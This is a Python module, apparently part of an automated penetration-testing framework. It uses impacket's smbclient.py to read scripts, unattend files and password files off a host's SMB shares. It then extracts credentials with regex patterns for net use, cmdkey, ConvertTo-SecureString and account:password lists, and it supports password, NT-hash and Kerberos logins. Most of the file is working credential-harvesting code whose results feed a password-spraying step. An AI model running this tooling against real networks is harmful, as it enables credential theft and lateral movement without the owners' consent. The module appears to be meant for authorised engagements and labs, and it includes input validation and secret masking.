"""Read chosen files off a host's SMB shares and take the credentials out of them (The Hacker
Recipes ad/movement/credentials/dumping/network-shares and local-files; MITRE ATT&CK T1135, Network
Share Discovery, in service of T1552, Unsecured Credentials).

`spider` lists the interesting files of a host's shares and downloads nothing. This reads the ones
worth reading: the batch and PowerShell scripts, unattend and answer files, config files, the files
named for passwords. On more than one lab domain -- and on engagements -- the first credential is
a line in one of them. What is found goes to the depot as an UNTESTED password: `spray` with the
account it names says whether it opens anything.

It is done with impacket's smbclient.py, one process per file, its commands in a file:
`-inputfile <file>` holding `use <share>`, `cat <path>`, `exit`. `cat` prints the file on the
standard output and writes nothing to the runner's disk. So what was read exists only in the job's
memory: the parser runs there, and only the credential candidates it found leave the job.

HYGIENE: a file's text can hold anything. It is parsed in the job and dropped; the core receives
the candidates (the depot's own loot_parsers.Parsed fields) and nothing of the file. The login
rides the command line as every tool's does (masked in what is recorded), and it is starred out of
the tool's own error lines.

INTERFACE VERIFIED against impacket's own SMB server, in the runner image (smbclient.py 0.13.1,
2026-12-09):
  * The commands come from a file (`-inputfile`): one per line. `use <share>` selects a share and
    lists nothing; `cat <path>` prints the file; `exit` leaves. A path keeps its spaces.
  * `cat` reads the WHOLE file into memory with no size limit, then decodes it (chardet) and prints
    it. The caller bounds what it asks for (the size the spider reported is checked here).
  * Everything is on the standard output and the error output stays empty:
        Impacket v0.13.1 - Copyright Fortra, LLC, and its affiliated companies.
        <blank>
        [*] Executing commands from cmds.txt
        # use share
         # cat finance/passwords.txt
        <the file>
        # exit
        <space>
  * The exit status is 0 also when nothing was read. A missing file says
    `[-] SMB SessionError: code: 0xc000000f - STATUS_NO_SUCH_FILE - {File Not Found} ...`; a share
    that does not exist, `[-] SMB SessionError: ... STATUS_OBJECT_PATH_NOT_FOUND ...`, and the
    commands after it `[-] No share selected`; a file that is not text, `[-] Output cannot be
    correctly decoded, are you sure the text is readable ?`.
  * A login that fell back to the guest account says `[*] GUEST Session Granted`: what follows is
    what a guest can read, which is less than the login's.
  * Without a password, a hash, a key, or -no-pass / -k, the tool prompts for a password on the
    terminal and dies (getpass: EOFError, exit 1). Every command line built here gives one.
  * `get <path>` would write the file into the working directory: not used, so that nothing that
    was read stays on the runner.
Not verified: a refused login against Windows (impacket's server takes any login). It is an
uncaught SessionError there, so a non-zero exit and a traceback in the error output: handled as
"the login did not get in".
"""

from __future__ import annotations

import ipaddress
import re

from pydantic import BaseModel, ConfigDict, Field, field_validator, model_validator

from . import tickets
from .logins import sam

from ..policy.scope import ActionClass

ACTION_CLASS = ActionClass.auth_traverse  # an authenticated read: nothing is changed, nothing is kept

TOOL = "smbclient.py"
IMPACKET_PY = "/opt/impacket/bin/python"
IMPACKET_BIN = "/opt/impacket/bin"
MAX_FILES = 50
MAX_BYTES = 2 * 1024 * 1024    # the most that is asked for (by the size the spider reported)
MAX_CHARS = 200_000             # the most of one file's text that is looked at
MAX_PER_FILE = 50               # credential candidates kept from one file
STARS = "********"

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only, never the secret
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^-@\s\\/:*?\"<>|\x00-\x1f][^@\s\\/:*?\"<>|\x00-\x1f]{0,255}(@[A-Za-z0-9_.-]{1,253})?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"  # the empty-LM placeholder impacket expects

# -- what smbclient.py said ---------------------------------------------------------------------------------

_MARKER = " # cat "        # the line before a file's text: a space, the shell's prompt, then the command
_EXIT = "\n# exit\n"
_ERROR = re.compile(r"^\s*\[-\]\s*(?P<msg>.+?)\s*$", re.M)
_STATUS = re.compile(r"(STATUS_[A-Z_]+)")
_GUEST = "GUEST Session Granted"
_NOT_TEXT = "Output cannot be correctly decoded"

# -- what is worth reading ----------------------------------------------------------------------------------

# The extensions whose files are text. A file the spider classified (by name, extension or
# keyword) with one of these, or with none at all when its name is one of the familiar ones.
TEXT_EXTS = {
    "txt", "text", "lst", "list", "log", "csv", "ps1", "psm1", "psd1", "ps2", "bat", "cmd", "vbs",
    "vbe", "js", "wsf", "sh", "py", "sql", "ini", "cfg", "conf", "config", "cnf", "xml", "json",
    "yml", "yaml", "env", "inf", "properties", "reg", "srt", "url",
    "git-credentials", "npmrc",  # dot-files: the part after the only dot is the "extension"
}
TEXT_NAMES = ("unattend.xml", "autounattend.xml", "sysprep.inf", "sysprep.xml", "web.config",
              "autologon", "shadow", "passwd", "credentials", ".git-credentials", ".npmrc",
              "vnc.ini", "unattended.txt", " passwords", "password", "pass", "credential")


def parse_size(text: str) -> int:
    """spider's size ("534 B", "1.20 KB") as bytes; 0 when it says nothing."""
    match = re.match(r"^\s*([\d.]+)\s*([KMGTPEZY]?B)\s*$", str(text or "").strip(), re.I)
    if not match:
        return 0
    units = {"B": 1, "KB": 1024, "MB": 1024 ** 2, "GB": 1024 ** 3, "TB": 1024 ** 4}
    return int(float(match[1]) * units[match[2].upper()])


def worth_reading(finding: dict, *, max_bytes: int = MAX_BYTES) -> bool:
    """Whether a finding of the spider is a file to read: text, by its extension, and not too big.
    A file with another extension is not, whatever it is called (passwords.xlsx, creds.kdbx: not
    text, or a keystore that needs a tool of its own, which `cat` would only refuse). A file with
    no extension is read when the spider knows its name (shadow, autologon, unattend) or found a
    credential word in it."""
    path = str(finding.get("path", "")).strip()
    base = re.split(r"[\\/]", path)[-1].lower()
    ext = base.rsplit(".", 1)[-1] if "." in base else ""
    label = str(finding.get("label", ""))
    if parse_size(finding.get("size", "")) > max_bytes:
        return False
    if ext in TEXT_EXTS:
        return True
    if ext:
        return False
    return (any(base == name or base.endswith(name) for name in TEXT_NAMES)
            or label.startswith("keyword:"))


# -- the request -------------------------------------------------------------------------------------------

class ShareFile(BaseModel):
    """One file to read: the share it is on and its path from the share's root."""

    model_config = ConfigDict(extra="forbid")

    share: str
    path: str

    @field_validator("share")
    @classmethod
    def _share(cls, value: str) -> str:
        # The share goes into a command file, one command per line: anything with a line break
        # would be a second command. It is passed to the server as the tree's name, as it is.
        value = value.strip()
        if not value or len(value) > 80 or _CONTROL.search(value) or value.startswith("-") or any(c in value for c in "/\\\"'"):
            raise ValueError("share: the share's name, one line, 80 characters at most")
        return value

    @field_validator("path")
    @classmethod
    def _path(cls, value: str) -> str:
        # The path goes into the same command file. It is relative to the share's root: no climb
        # out of it, no absolute path, no wildcards (cat takes one file's name).
        value = value.strip().replace("/", "\\")
        if (not value or len(value) > 400 or _CONTROL.search(value) or value.startswith("\\")
                or value.startswith("-") or any(char in value for char in "*?")):
            raise ValueError("path: one file's path from the share's root, no wildcards, one line")
        if any(part in ("..", ".") for part in value.split("\\")):
            raise ValueError("path: relative to the share's root, with no '..'")
        return value

    def command(self) -> str:
        return f"use {self.share}\ncat {self.path}\nexit\n"

    def where(self) -> str:
        return f"{self.share}\\{self.path}"


def _check_host(cls, value: str) -> str:
    value = value.strip()
    try:
        ipaddress.ip_address(value)
    except ValueError:
        raise ValueError("host must be an IP address so egress can be checked") from None
    return value


def _check_domain(cls, value: str | None) -> str | None:
    if value is None:
        return None
    value = value.strip().rstrip(".").lower()
    if not value:
        return None
    if not _FQDN.match(value) or "." not in value:
        raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
    return value


def _check_username(cls, value: str) -> str:
    value = value.strip()
    if value.startswith("-") or not _USERNAME.match(value):
        raise ValueError("username: sAMAccountName or user@domain, no leading '-', spaces or control characters")
    return value


def _check_password(cls, value: str | None) -> str | None:
    if value is None:
        return None
    if _CONTROL.search(value) or not value:
        raise ValueError("password must not be empty or contain control characters")
    return value


def _check_hash(cls, value: str | None) -> str | None:
    if value is None:
        return None
    value = value.strip().lower()
    if len(value) != 32 or not _HEX.match(value):
        raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
    return value


def _check_aes(cls, value: str | None) -> str | None:
    if value is None:
        return None
    value = value.strip().lower()
    if len(value) not in (32, 64) or not _HEX.match(value):
        raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
    return value


def _check_dc_ip(cls, value: str | None) -> str | None:
    if value is None:
        return None
    try:
        return str(ipaddress.ip_address(value.strip()))
    except ValueError:
        raise ValueError("dc_ip: the domain controller's IP address (the runner resolves no name)") from None


def _check_login(cls, values) -> None:
    """Exactly one login, and what a Kerberos one needs (tools/tickets.py)."""
    password, nt_hash, aes_key, use_ccache, ccache_b64, dc_ip, hostname = values
    if sum([password is not None, nt_hash is not None, aes_key is not None, use_ccache]) != 1:
        raise ValueError("give exactly one of: password, nt_hash, aes_key, or use_ccache (a Kerberos ticket)")
    if use_ccache != (ccache_b64 is not None):
        raise ValueError("use_ccache and ccache_b64 go together: the ticket is the login")
    if use_ccache or aes_key is not None:
        if dc_ip is None:
            raise ValueError("a Kerberos login needs dc_ip: the domain controller's address (the runner resolves no name)")
        if hostname is None:
            raise ValueError("a Kerberos login needs hostname: the host's DNS name, which the ticket names")


def _check_dns(cls, value: str | None) -> str | None:
    return None if value is None else tickets.check_fqdn(value)


def _check_ccache(cls, value: str | None) -> str | None:
    if value is not None:
        tickets.ccache_bytes(value)  # checks it; the request keeps the text it was given
    return value


class FileReadRequest(BaseModel):
    """A runnable read: the host, the login, and the files. Everything a file holds is produced by
    the runner and never rides this model."""

    model_config = ConfigDict(extra="forbid")

    host: str
    username: str
    domain: str | None = None  # omitted (with local_auth) for a local account
    local_auth: bool = False
    files: list[ShareFile] = Field(min_length=1, max_length=MAX_FILES)
    # exactly one login
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None
    use_ccache: bool = False
    ccache_b64: str | None = None
    dc_ip: str | None = None
    hostname: str | None = None

    _address = field_validator("host")(classmethod(_check_host))
    _realm = field_validator("domain")(classmethod(_check_domain))
    _user = field_validator("username")(classmethod(_check_username))
    _pw = field_validator("password")(classmethod(_check_password))
    _nt = field_validator("nt_hash", "lm_hash")(classmethod(_check_hash))
    _aes = field_validator("aes_key")(classmethod(_check_aes))
    _cache = field_validator("ccache_b64")(classmethod(_check_ccache))
    _dc = field_validator("dc_ip")(classmethod(_check_dc_ip))
    _dns = field_validator("hostname")(classmethod(_check_dns))

    @model_validator(mode="after")
    def _coherent(self) -> FileReadRequest:
        _check_login(None, (self.password, self.nt_hash, self.aes_key, self.use_ccache, self.ccache_b64,
                            self.dc_ip, self.hostname))
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        if self.local_auth == (self.domain is not None):
            raise ValueError("give either domain or local_auth, not both")
        seen = {(f.share.lower(), f.path.lower()) for f in self.files}
        if len(seen) != len(self.files):
            raise ValueError("each file once")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def kerberos(self) -> bool:
        return self.use_ccache or self.aes_key is not None

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"

    def _target(self, mask: bool) -> str:
        """smbclient.py's positional: [domain/]login[:secret]@target. A Kerberos login names the
        host as the ticket does; -target-ip carries the address."""
        dompart = "" if self.local_auth else f"{self.domain}/"
        if self.kerberos():
            return f"{dompart}{sam(self.username)}@{self.hostname}"
        if self.password is not None:
            return f"{dompart}{sam(self.username)}:{STARS if mask else self.password}@{self.host}"
        return f"{dompart}{sam(self.username)}@{self.host}"

    def login_secrets(self) -> set[str]:
        """The secret values the job itself logs in with, lower-cased."""
        return {value.lower() for value in (self.password, self.nt_hash, self.aes_key, self.ccache_b64) if value}


class FileReadSpec(BaseModel):
    """The persistable part: everything but the login. The plan stores this and names one depot
    item, a login (credential_id) or a Kerberos ticket (ticket_id); the engine reveals it at run
    time and calls to_request()."""

    model_config = ConfigDict(extra="forbid")

    host: str
    username: str
    credential_id: str | None = None
    ticket_id: str | None = None
    domain: str | None = None
    local_auth: bool = False
    files: list[ShareFile] = Field(min_length=1, max_length=MAX_FILES)
    dc_ip: str | None = None
    hostname: str | None = None

    _address = field_validator("host")(classmethod(_check_host))
    _realm = field_validator("domain")(classmethod(_check_domain))
    _user = field_validator("username")(classmethod(_check_username))
    _dc = field_validator("dc_ip")(classmethod(_check_dc_ip))
    _dns = field_validator("hostname")(classmethod(_check_dns))

    @field_validator("credential_id", "ticket_id")
    @classmethod
    def _loot_id(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id and ticket_id are depot loot ids")
        return value

    @model_validator(mode="after")
    def _coherent(self) -> FileReadSpec:
        if (self.credential_id is not None) == (self.ticket_id is not None):
            raise ValueError("name exactly one login: credential_id (a password, NT hash or AES key) or ticket_id (a Kerberos ticket)")
        if self.ticket_id is not None and (self.dc_ip is None or self.hostname is None):
            raise ValueError("a Kerberos ticket needs dc_ip (the domain controller's address) and hostname (the host's DNS name)")
        if self.local_auth == (self.domain is not None):
            raise ValueError("give either domain or local_auth, not both")
        seen = {(f.share.lower(), f.path.lower()) for f in self.files}
        if len(seen) != len(self.files):
            raise ValueError("each file once")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, **secret) -> FileReadRequest:
        if self.ticket_id is not None:
            secret = {"use_ccache": True, **secret}  # the engine revealed ccache_b64
        return FileReadRequest(
            host=self.host, username=self.username, domain=self.domain, local_auth=self.local_auth,
            files=self.files, dc_ip=self.dc_ip, hostname=self.hostname, **secret,
        )


# -- the command line ---------------------------------------------------------------------------------------

def build_argv(req: FileReadRequest, file: ShareFile, *, commands_path: str, mask: bool = False) -> list[str]:
    """smbclient.py's command line for one file. The commands are in `commands_path`, inside the
    job's workspace; the file's text comes back on the standard output and nothing is written."""
    argv = [IMPACKET_PY, f"{IMPACKET_BIN}/{TOOL}", "-target-ip", req.host, "-inputfile", commands_path]
    if req.nt_hash is not None:
        argv += ["-hashes", STARS if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["-aesKey", STARS if mask else req.aes_key, "-k", "-no-pass", "-dc-ip", req.dc_ip or ""]
    elif req.use_ccache:
        argv += ["-k", "-no-pass", "-dc-ip", req.dc_ip or ""]
    # A password rides the positional; a hash, a key or -no-pass each stops the tool prompting
    # for one (read in its main: it prompts only when it has no password, hash, key or -no-pass).
    argv.append(req._target(mask))
    # The secret and the runner-written paths are exempt from the structural-arg check (on Windows
    # a path carries backslashes and a colon); every other argument must be plain.
    exempt = {req.password, req.aes_key, req._hashes() if req.nt_hash else None, STARS, commands_path,
              req._target(mask=True), req._target(mask=False)}
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_command(req: FileReadRequest) -> str:
    """The command the plan shows: the first file, and a count."""
    argv = build_argv(req, req.files[0], commands_path="<workspace>/cmds.txt", mask=True)
    more = f"  (+{len(req.files) - 1} more file{'s' if len(req.files) > 2 else ''})" if len(req.files) > 1 else ""
    return " ".join(argv) + more


# -- reading smbclient.py's output --------------------------------------------------------------------------

def parse_cat(stdout: str, file: ShareFile) -> dict:
    """What one run read: {status, text, note}. status is read | empty | missing | not_text |
    refused | no_share | nothing_said. `text` is the file as the tool printed it, for the parser
    in the job and for nothing else."""
    if _GUEST in stdout:
        note = "the login fell back to the guest account: what follows is what a guest can read"
    else:
        note = ""
    marker = f"{_MARKER}{file.path}\n"
    at = stdout.find(marker)
    if at < 0:
        errors = _ERROR.findall(stdout)
        status = "no_share" if any("No share selected" in e for e in errors) else "nothing_said"
        said = "; ".join(errors)
        return {"status": status, "text": "", "note": note or (said[max(len(said) - 300, 0):] if errors else
                                                              "smbclient.py printed no file and no reason")}
    body = stdout[at + len(marker):]
    end = body.rfind(_EXIT)
    if end < 0:
        return {"status": "nothing_said", "text": "", "note": "the run did not end its command list"}
    body = body[:end]
    errors = _ERROR.findall(body)
    if errors:
        first = errors[0]
        code = next(iter(_STATUS.findall(first)), "")
        if "NO_SUCH_FILE" in code or "OBJECT_NAME_NOT_FOUND" in code or "PATH_NOT_FOUND" in code:
            status = "missing"
        elif _NOT_TEXT in first:
            status = "not_text"
        else:
            status = "refused"   # a directory, access denied, a refused login: the tool's line says which
        return {"status": status, "text": "", "note": note or first[:300]}
    if not body.strip():
        return {"status": "empty", "text": "", "note": note}
    # print() added one line break after the file
    return {"status": "read", "text": body[:-1] if body.endswith("\n") else body, "note": note}


# -- the credentials in a file's text -----------------------------------------------------------------------

def _unquote(value: str) -> str:
    """What a quoted value holds. A quote that only closes is dropped too: the opening one was
    outside what the pattern matched, as in `'Password: x'`."""
    value = value.strip()
    while len(value) >= 2 and value[0] == value[-1] and value[0] in "\"'":
        value = value[1:-1].strip()
    if len(value) >= 2 and value[-1] in "\"'" and value[0] not in "\"'":
        value = value[:-1].strip()
    return value


# What a line that holds a credential looks like: a command or a setting that names the password
# (`user` when the line names the account too). Matched case-insensitively, one line at a time.
_QUOTED = r"(?:\"[^\"]*\"|'[^']*')"
_Q = rf"(?:{_QUOTED}|[^\s;]+)"
_ACCOUNT = r"[A-Za-z0-9][\w.\\@-]{1,63}"
PATTERNS: tuple[tuple[str, re.Pattern], ...] = (
    ("net use", re.compile(rf"\bnet\s+use\b.*?/user:(?P<user>{_Q})\s+(?P<pw>{_Q})", re.I)),
    ("net user", re.compile(rf"\bnet\s+user\s+(?P<user>{_Q})\s+(?P<pw>{_Q})(?=\s+/add\b|\s*$)", re.I)),
    ("cmdkey", re.compile(rf"\bcmdkey\b.*?/user:(?P<user>{_Q})\s+/pass:(?P<pw>{_Q})", re.I)),
    ("ConvertTo-SecureString", re.compile(rf"ConvertTo-SecureString\s+(?:-String\s+)?(?P<pw>{_Q})", re.I)),
    ("password parameter", re.compile(rf"(?<![\w-])-Password\s+(?P<pw>{_Q})", re.I)),
    ("variable", re.compile(rf"\$(?:\w*pass\w*|\w*pwd\w*|\w*cred\w*)\s*=\s*(?P<pw>{_QUOTED})", re.I)),
    # a setting: a quoted value, or a bare one that runs to the end of the line. A bare word with
    # more after it is the start of a command (`$password = ConvertTo-SecureString ...`).
    ("password is", re.compile(rf"\bpass(?:word|wd)?\s*(?:is|[:=])\s*(?P<pw>{_QUOTED}|[^\s\"']+)['\"]?\s*$", re.I)),
)
# The shape of a list, one credential per line: an account, a sign or a space, a password.
ACCOUNT_FIRST = re.compile(rf"^\s*(?P<user>{_ACCOUNT})\s*[:;,|\t]\s*(?P<pw>[^\s:;,|]{{3,}})\s*$")
SPACE_FIRST = re.compile(rf"^\s*(?P<user>{_ACCOUNT})\s+(?P<pw>\S{{3,}})\s*$")
# What is not a password however it was captured: a switch, a mask, a variable, an expression, a
# flag. (The words "password" and "secret" are kept: they are also real, weak passwords.)
_NOT_A_SECRET = re.compile(
    r"^(?:true|false|none|null|nil|n/a|yes|no|on|off|0|1|[-/*]+|x+|<[^>]*>|\.{3,}|\$\S*|\$\{.*\}|%\S*"
    r"|\(.*\)|-[\w.-]+|/[\w.\\-]+)$", re.I)


def _real(secret: str) -> bool:
    """Whether this is a password and not a placeholder, a variable or a mask."""
    return 1 <= len(secret) <= 128 and not _CONTROL.search(secret) and not _NOT_A_SECRET.match(secret.strip())


def _split(user: str, domain: str | None) -> tuple[str, str]:
    """(account, realm) out of 'DOM\\user', 'DOM/user', 'user@dom' or a bare name. The realm is
    the one the line wrote, else the domain of the request."""
    user = _unquote(user).strip()
    realm = ""
    for sep in ("\\", "/"):
        if sep in user:
            realm, user = user.rsplit(sep, 1)
    if "@" in user and "." in user.split("@", 1)[1]:
        user, realm = user.rsplit("@", 1)
    if user.lower() in {"password", "passwd", "pwd", "pass", "passwords"}:
        # `password: x` read as a list line: the first word is not an account
        user = ""
    return user.strip(), (realm or domain or "").strip(".")


def secrets_in(text: str, *, domain: str | None, filename: str) -> list[dict]:
    """The credential candidates in a file's text: the depot's own Parsed fields, one per candidate,
    all untested. A line that names a command or a setting is read by what it is (a `net use`, a
    `-Password`, a variable). A list -- an account, a sign or a space, a password, once per line --
    is read as one when the file is named for credentials, or when enough lines have that shape;
    the space form only in a file named for them (two words make a line anywhere). A file named for
    passwords with no account in it is a list of passwords alone."""
    found: dict[tuple, dict] = {}
    lines = text[:MAX_CHARS].splitlines()
    named = re.search(r"pass|pwd|cred|account|login|user", filename, re.I) is not None
    by_shape = sum(1 for line in lines if len(line) < 200 and ACCOUNT_FIRST.match(line)) >= 3

    def keep(user: str, password: str, how: str, number: int) -> None:
        password = _unquote(password)
        if not _real(password):
            return
        account, realm = _split(user, domain) if user else ("", (domain or "").strip("."))
        key = (account.lower(), realm.lower(), password)
        if key in found or len(found) >= MAX_PER_FILE:
            return
        found[key] = {
            "kind": "password", "value": password, "account": account, "realm": realm,
            "label": f"read from {filename} ({how})", "context": "", "found_on": [], "works_on": [],
            "tags": [], "meta": {"how": how, "line": str(number)}, "valid": False,
        }

    for number, line in enumerate(lines, 1):
        if len(line) > 2000:
            continue  # one line of data (a base64 blob): nothing anyone typed
        named_hit = False
        for how, pattern in PATTERNS[:-1]:
            if match := pattern.search(line):
                named_hit = True
                keep(match.groupdict().get("user", ""), match.group("pw"), how, number)
        # the bare setting comes last: a line that named its command already gave its password
        # (`cmdkey ... /pass:Winter` is not also "pass: Winter" for an unnamed account)
        if not named_hit:
            if match := PATTERNS[-1][1].search(line):
                keep("", match.group("pw"), PATTERNS[-1][0], number)
        if named or by_shape:
            match = ACCOUNT_FIRST.match(line) or (SPACE_FIRST.match(line) if named and _wordy(line) else None)
            if match:
                keep(match.group("user"), match.group("pw"), "list", number)
    if named and not found:
        for number, line in enumerate(lines, 1):
            if len(line.strip()) <= 64 and re.fullmatch(r"\S{3,64}", line.strip()):
                keep("", line.strip(), "line", number)
    return list(found.values())


def _wordy(line: str) -> bool:
    """Whether a line of two words looks like "account password" rather than a sentence: the
    second word has a digit, a symbol or both cases, and does not end a sentence."""
    words = line.split()
    if len(words) != 2:
        return False
    second = words[1]
    if second.endswith((".", ",", ":", ";")) or words[0].lower() in {"password", "username", "user", "login"}:
        return False
    return bool(re.search(r"[\d\W_]", second)) or (re.search(r"[a-z]", second) and re.search(r"[A-Z]", second))
